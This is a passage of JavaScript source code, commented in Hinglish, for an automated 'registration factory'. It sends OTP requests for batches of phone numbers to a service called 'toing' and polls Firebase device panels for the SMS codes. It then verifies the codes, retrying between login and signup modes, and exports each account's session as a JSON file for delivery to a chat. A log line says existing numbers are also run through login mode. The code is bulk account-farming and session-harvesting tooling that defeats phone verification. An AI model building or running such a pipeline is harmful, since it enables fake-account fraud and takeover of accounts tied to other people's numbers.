  // POLL BUDGET: ek hi poll se SAARE tickets check karo, parallel.
  // Pehle ye loop ticket-by-ticket `await` karta tha — 60 pending tickets aur
  // 1-2s per Firebase fetch ka matlab aakhri ticket ka deadline nikal jata tha,
  // isliye logs me 60 numbers ek hi second me `(0 polls)` timeout ho gaye.
  // Ek poll round ke liye shared fetch cache.
  //
  // ⚠️ PROD PROBLEM: ek panel (deviceId) apne saare OTP ek hi node
  // `messages/<deviceId>` par likhta hai. Pehle har ticket apna alag
  // fetch karta tha — 20 tickets = 20 IDENTICAL requests, har ek 1-2s.
  // Isi wajah se 4s ka per-ticket budget khatam ho jata tha aur OTP milne
  // se pehle timeout ho jata tha ("0 sessions" ka asli karan).
  //
  // Ab ek round me same URL sirf EK baar jaata hai aur baaki tickets uska
  // result share karte hain. 20 tickets = 1-2 requests.
  _makeRoundFetch(ttlMs = 2_000) {
    const cache = new Map(); // url -> { at, text }
    const base = this.fetchImpl;
    const self = this;
    return async function roundFetch(url, init) {
      const key = String(url);
      const hit = cache.get(key);
      const now = Date.now();
      if (hit && now - hit.at < ttlMs) {
        return {
          ok: hit.ok,
          status: hit.status,
          text: async () => hit.text,
          json: async () => JSON.parse(hit.text),
        };
      }
      const res = await base(url, init);
      // Body ek hi baar padho — original caller ke liye clone ki zaroorat nahi
      const text = await res.text();
      cache.set(key, { at: now, text, ok: res.ok, status: res.status });
      self.stats.pollsShared = (self.stats.pollsShared || 0) + 1;
      return {
        ok: res.ok,
        status: res.status,
        text: async () => text,
        json: async () => JSON.parse(text),
      };
    };
  }

  async _pollGroup(source, tickets) {
    const cfg = this.getRuntimeConfig();
    const acceptAnyAfterMs = clamp(cfg.factoryAcceptAnyMs ?? 18_000, 0, 60_000);
    const perTicketTimeout = clamp(cfg.factoryPollTicketMs ?? 4_000, 500, 30_000);
    const maxParallel = clamp(cfg.factoryPollParallel ?? 20, 1, 100);

    // Round-robin: har round me sabse purane tickets pehle
    const queue = [...tickets].sort((a, b) => a.sentAt - b.sentAt);

    while (queue.length && !this._aborted()) {
      const batch = queue.splice(0, maxParallel);
      const now = Date.now();
      const live = [];
      for (const ticket of batch) {
        // deadline 0 = pehla poll baaki hai (receive loop timeout handle karta hai)
        if (ticket.deadline && now >= ticket.deadline) continue;
        live.push(ticket);
      }
      if (!live.length) break;

      // Har round ka apna fetch cache — 20 tickets, 1-2 requests
      const roundFetch = this._makeRoundFetch(2_000);

      await Promise.all(live.map(async (ticket) => {
        if (this._aborted()) return;
        if (!ticket.deadline) {
          // YE PEHLA POLL HAI — ab budget shuru
          ticket.deadline = Date.now() + clamp(cfg.factoryOtpBudgetMs ?? 45_000, 3_000, 180_000);
          ticket.firstPollAt = Date.now();
        }
        ticket.polls += 1;
        this._setActivity(ticket.phone, STAGES.RECEIVING, {
          mode: ticket.mode, detail: `${ticket.polls} polls`,
        });
        try {
          const res = await this.waitForOtpCode(source, ticket.phone, {
            deviceIds: [ticket.deviceId, ticket.sendDeviceId].filter(Boolean),
            exclude: ticket.watermark,
            rejectedCodes: ticket.rejectedCodes,
            waitMs: 0,
            timeoutMs: Math.min(perTicketTimeout, Math.max(500, ticket.deadline - Date.now())),
            pollMs: 250,
            acceptAnyAfterMs,
            sinceTs: ticket.sentAt - 15_000,
            allowStale: true,
            shouldAbort: () => this._aborted(),
            fetchImpl: roundFetch,
          });

          if (res?.aborted || this._aborted()) return;
          if (!res?.ok || !/^\d{6}$/.test(String(res.code || ''))) return;

          // OTP mila — queue se hatao aur VERIFY par bhejo
          this.queues.receive.items = this.queues.receive.items.filter((t) => t !== ticket);
          const latency = res.ts ? res.ts - ticket.sentAt : Date.now() - ticket.sentAt;
          this.stats.otpReceived += 1;
          this.poller.note(latency);
          this.panels.noteOk(ticket.deviceId, latency);

          this.queues.verify.push({ ...ticket, otp: String(res.code), latencyMs: latency });
          this._setActivity(ticket.phone, STAGES.VERIFYING, {
            mode: ticket.mode, detail: `${(latency / 1000).toFixed(1)}s`,
          });
          this._log('info', `📬 OTP ${ticket.phone} (${(latency / 1000).toFixed(1)}s, ${ticket.mode}) → verify`);
        } catch (err) {
          const msg = String(err?.message || err).slice(0, 200);
          if (isDeadSourceError(msg)) {
            // Panel mar chuka hai — ab iske saare tickets fail karna bekaar.
            this._markSourceDead(source, msg);
            this._failTicketsOfDeadSource(source, msg);
            return;
          }
          this._log('error', `poll ${ticket.phone}: ${msg.slice(0, 80)}`);
        }
      }));
    }
  }

  _onTimeout(ticket) {
    const cfg = this.getRuntimeConfig();
    this.stats.otpTimeouts += 1;
    this.panels.noteFail(ticket.deviceId);
    try { this.db.releaseClaim(ticket.phone, -1); } catch { /* ignore */ }
    const coolMin = Number(cfg.otpTimeoutCooldownMin ?? 10);
    if (coolMin > 0) {
      try {
        this.db.markNumberUsed(ticket.phone, {
          status: 'otp_timeout_cool', slotId: -1,
          cooldownMs: coolMin * 60_000, source: 'factory_timeout',
        });
      } catch { /* ignore */ }
    }
    this._setActivity(ticket.phone, STAGES.FAIL, { mode: ticket.mode, detail: 'otp timeout' });
    this._drop(ticket.phone);
    this._log('info', `⏱ timeout ${ticket.phone} (${ticket.polls} polls)`);
  }

  // ── STAGE 4: VERIFY — mode ke hisaab se is_new ──────────────────────────
  async _verifyWorker(workerNo) {
    while (!this._aborted()) {
      const item = this.queues.verify.shift();
      if (!item) { await sleep(120); continue; }
      const phone = item.phone;
      this._setActivity(phone, STAGES.VERIFYING, { mode: item.mode });
      const isNew = item.mode !== 'login'; // unknown → signup path (naya number)
      try {
        const res = await this.toingClient.verifyOtp({
          mobile: phone,
          otp: item.otp,
          sid: item.sid,
          tid: item.tid,
          deviceId: item.sendDeviceId,
          isNew,
        }, {
          shouldAbort: () => this._aborted(),
          preferredKey: item.key || '',
        });

        if (res?.aborted || this._aborted()) { this._drop(phone); continue; }
        if (!res?.ok) {
          this.stats.verifyFails += 1;
          const reason = String(res?.reason || 'verify failed');
          this._log('info', `⚠️ verify fail ${phone} (${item.mode}): ${reason.slice(0, 70)}`);
          // Login mode fail → signup mode se ek retry
          if (item.mode === 'login' && !item.retriedAsSignup) {
            this.queues.send.unshift({ ...item, mode: 'signup', retriedAsSignup: true });
            this._setActivity(phone, STAGES.QUEUED, { mode: 'signup', detail: 'retry signup' });
            continue;
          }
          // Unknown mode (check_mobile ka jawab nahi mila) → signup try fail
          // hua to login se ek retry. Isse "❔ unknown" numbers bhi khatam
          // hote hain instead of seedha fail.
          if (item.mode === 'unknown' && !item.retriedAsLogin) {
            this.queues.send.unshift({ ...item, mode: 'login', retriedAsLogin: true });
            this._setActivity(phone, STAGES.QUEUED, { mode: 'login', detail: 'retry login' });
            continue;
          }
          if (item.mode === 'login' && item.retriedAsLogin === undefined && item.retriedAsSignup === undefined && false) {
            // (reserved) — koi extra retry nahi
          }
          this.stats.failedNumbers += 1;
          this._setActivity(phone, STAGES.FAIL, { detail: reason.slice(0, 40) });
          this._drop(phone);
          continue;
        }

        this.stats.verified += 1;
        this.queues.export.push({ ...item });
        this._setActivity(phone, STAGES.EXPORTING, { mode: item.mode });
        this._log('info', `🔐 verified ${phone} (${item.mode}) → export`);
      } catch (err) {
        this.stats.verifyFails += 1;
        this._log('error', `verify ${phone}: ${String(err?.message || err).slice(0, 90)}`);
        this._setActivity(phone, STAGES.FAIL, { detail: 'verify error' });
        this._drop(phone);
      }
    }
  }

  // ── STAGE 5: EXPORT — session nikaalo aur DB me commit ──────────────────
  async _exportWorker(workerNo) {
    const cfg = this.getRuntimeConfig();
    while (!this._aborted()) {
      const item = this.queues.export.shift();
      if (!item) { await sleep(150); continue; }
      const phone = item.phone;
      this._setActivity(phone, STAGES.EXPORTING, { mode: item.mode });

      try {
        const res = await this.toingClient.exportAccount(phone, {
          otpState: { sid: item.sid, tid: item.tid, key: item.key, deviceId: item.sendDeviceId },
          shouldAbort: () => this._aborted(),
          preferredKey: item.key || '',
        });
        if (res?.aborted || this._aborted()) { this._drop(phone); continue; }

        if (!res?.ok || !res?.exportObj) {
          this.stats.exportFails += 1;
          this._log('info', `⚠️ export fail ${phone}`);
          this.stats.failedNumbers += 1;
          this._setActivity(phone, STAGES.FAIL, { detail: 'export fail' });
          this._drop(phone);
          continue;
        }

        const committed = this.db.commitCompletedSignup({
          phone,
          slotId: -1,
          otpBot: `factory:${item.mode}:${String(item.source?.name || 'fb').slice(0, 10)}`,
          isNew: item.mode !== 'login',
          exportObj: res.exportObj,
          fileName: `toing-${phone}.json`,
          deliveryChatId: cfg.deliveryChatId || cfg.primaryOwnerId || '',
          cooldownDays: cfg.usedCooldownDays || 30,
          durationMs: Date.now() - item.sentAt,
        });

        this.stats.exported += 1;
        this._setActivity(phone, STAGES.DONE, { mode: item.mode, detail: `#${committed?.sessionId || '?'}` });
        this._log('info', `✅ SESSION ${phone} (${item.mode}) — ${(item.latencyMs / 1000).toFixed(1)}s`);
        // Done entries ko 2 min baad list se hatao (panel saaf rahe)
        setTimeout(() => this._drop(phone), 120_000).unref?.();

        if (typeof this.onSession === 'function') {
          try {
            await this.onSession({
              phone,
              mode: item.mode,
              sessionId: committed?.sessionId || 0,
              fileName: committed?.fileName || '',
              latencyMs: item.latencyMs || 0,
              sourceName: String(item.source?.name || ''),
            });
          } catch { /* callback optional */ }
        }
      } catch (err) {
        this.stats.exportFails += 1;
        this._log('error', `export ${phone}: ${String(err?.message || err).slice(0, 90)}`);
        this._setActivity(phone, STAGES.FAIL, { detail: 'export error' });
        this._drop(phone);
      }
    }
  }

  // ── Public API ──────────────────────────────────────────────────────────
  async start() {
    if (this.running) return { ok: true, alreadyRunning: true };
    const sources = this.db.listFirebaseRunSources();
    if (!sources.length) return { ok: false, reason: 'no_sources', error: 'Koi Firebase source nahi hai' };

    const cfg = this.getRuntimeConfig();
    this.running = true;
    this.stopRequested = false;
    this.startedAt = Date.now();

    const probe = clamp(cfg.factoryProbeWorkers ?? 6, 1, 60);
    const send = clamp(cfg.factorySendWorkers ?? 6, 1, 60);
    const receive = clamp(cfg.factoryReceiveWorkers ?? 2, 1, 20);
    const verify = clamp(cfg.factoryVerifyWorkers ?? 4, 1, 60);
    const exportW = clamp(cfg.factoryExportWorkers ?? 4, 1, 60);

    this.poller = new PollTuner({
      minMs: cfg.factoryTickMinMs ?? 400,
      maxMs: cfg.factoryTickMaxMs ?? 3_000,
      startMs: cfg.factoryTickStartMs ?? 1_200,
    });

    this._workers = [this._stockLoop()];
    for (let i = 0; i < probe; i++) this._workers.push(this._probeWorker(i + 1));
    for (let i = 0; i < send; i++) this._workers.push(this._sendWorker(i + 1));
    for (let i = 0; i < receive; i++) this._workers.push(this._receiveWorker(i + 1));
    for (let i = 0; i < verify; i++) this._workers.push(this._verifyWorker(i + 1));
    for (let i = 0; i < exportW; i++) this._workers.push(this._exportWorker(i + 1));

    this._log('info', `🏭 FACTORY start — probe:${probe} send:${send} receive:${receive} verify:${verify} export:${exportW}`);
    this._log('info', '   existing numbers bhi chalenge (login mode) — koi skip nahi');

    return {
      ok: true,
      mode: 'factory',
      workers: { probe, send, receive, verify, export: exportW },
      sources: sources.length,
    };
  }

  async stop({ gracefulMs = 10_000 } = {}) {
    this.stopRequested = true;
    await Promise.race([
      Promise.allSettled(this._workers).catch(() => {}),
      sleep(Math.max(500, Number(gracefulMs) || 10_000)),
    ]);
    for (const stage of Object.values(this.queues)) stage.clear();
    for (const entry of [...this.activity.keys()]) {
      try { this.db.releaseClaim(entry, -1); } catch { /* ignore */ }
    }
    this.activity.clear();
    this._workers = [];
    this.running = false;
    this._log('info', '🛑 FACTORY stopped');
    return { ok: true };
  }

  getSnapshot() {
    const now = Date.now();
    const elapsedSec = this.startedAt ? Math.max(1, Math.round((now - this.startedAt) / 1000)) : 0;
    const stages = this.byStage();
    const rate = elapsedSec ? Number(((this.stats.exported / elapsedSec) * 60).toFixed(2)) : 0;

    const fmt = (list) => list.map((e) => ({
      phone: e.phone,
      mode: e.mode || '',
      ageSec: Math.round((now - e.since) / 1000),
      detail: e.detail || '',
    }));

    return {
      running: this.running,
      mode: 'factory',
      elapsedSec,
      ratePerMinute: rate,
      stock: this.stock.size,
      tickMs: this.poller.ms,
      queues: {
        probe: this.stock.size, // stock hi probe ka backlog hai
        send: this.queues.send.size,
        receive: this.queues.receive.size,
        verify: this.queues.verify.size,
        export: this.queues.export.size,
      },
      stages: {
        queued: fmt(stages[STAGES.QUEUED] || []),
        probing: fmt(stages[STAGES.PROBING] || []),
        sending: fmt(stages[STAGES.SENDING] || []),
        receiving: fmt(stages[STAGES.RECEIVING] || []),
        verifying: fmt(stages[STAGES.VERIFYING] || []),
        exporting: fmt(stages[STAGES.EXPORTING] || []),
      },
      counts: {
        queued: (stages[STAGES.QUEUED] || []).length,
        probing: (stages[STAGES.PROBING] || []).length,
        sending: (stages[STAGES.SENDING] || []).length,
        receiving: (stages[STAGES.RECEIVING] || []).length,
        verifying: (stages[STAGES.VERIFYING] || []).length,
        exporting: (stages[STAGES.EXPORTING] || []).length,
      },
      stats: { ...this.stats },
      panels: this.panels.snapshot(),
      lastPoolError: this._lastPoolError,
      exhausted: Boolean(this.exhausted),
      exhaustion: this._exhaustionDiag || null,
      // Dead panels — panel par saaf dikhte hain, owner ko pata chale
      // ki "0 sessions" ki wajah script nahi, mara hua database hai.
      deadSources: this.deadSources.size,
      deadSourceList: [...this.deadSources.entries()].map(([key, d]) => ({
        key,
        name: d.name,
        url: d.url,
        error: d.error.slice(0, 160),
        hits: d.hits,
        untilIn: Math.max(0, Math.round((d.until - Date.now()) / 1000)),
      })),
      recent: this.events.slice(-10),
    };
  }
}

export default RegistrationFactory;
